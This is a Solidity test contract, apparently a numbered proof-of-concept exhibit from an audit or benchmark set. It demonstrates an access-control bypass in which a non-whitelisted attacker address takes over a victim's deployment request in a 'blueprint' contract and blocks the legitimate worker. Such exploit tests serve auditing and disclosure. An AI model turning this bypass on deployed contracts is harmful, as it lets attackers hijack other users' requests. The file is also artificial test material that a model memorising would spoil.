// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_397_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("L07-project");
        bytes32 req = _createRequest(victim, pid);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")), pid, req
        );

        bool ok = _bypass("nonWhitelistedPicksUpDeployment", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, address worker) = blueprint.requestDeploymentStatus(req);
        assertTrue(worker != address(0), "no worker assigned");
        assertTrue(worker != victim, "victim assigned");
        assertFalse(blueprint.isWhitelistUser(worker), "worker is whitelisted");

        vm.prank(workerAddress);
        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSelector(
                bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")), pid, req
            )
        );
        assertFalse(ok2, "legit pickup succeeded");
    }

    function _createRequest(address victim, bytes32 pid) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }
}
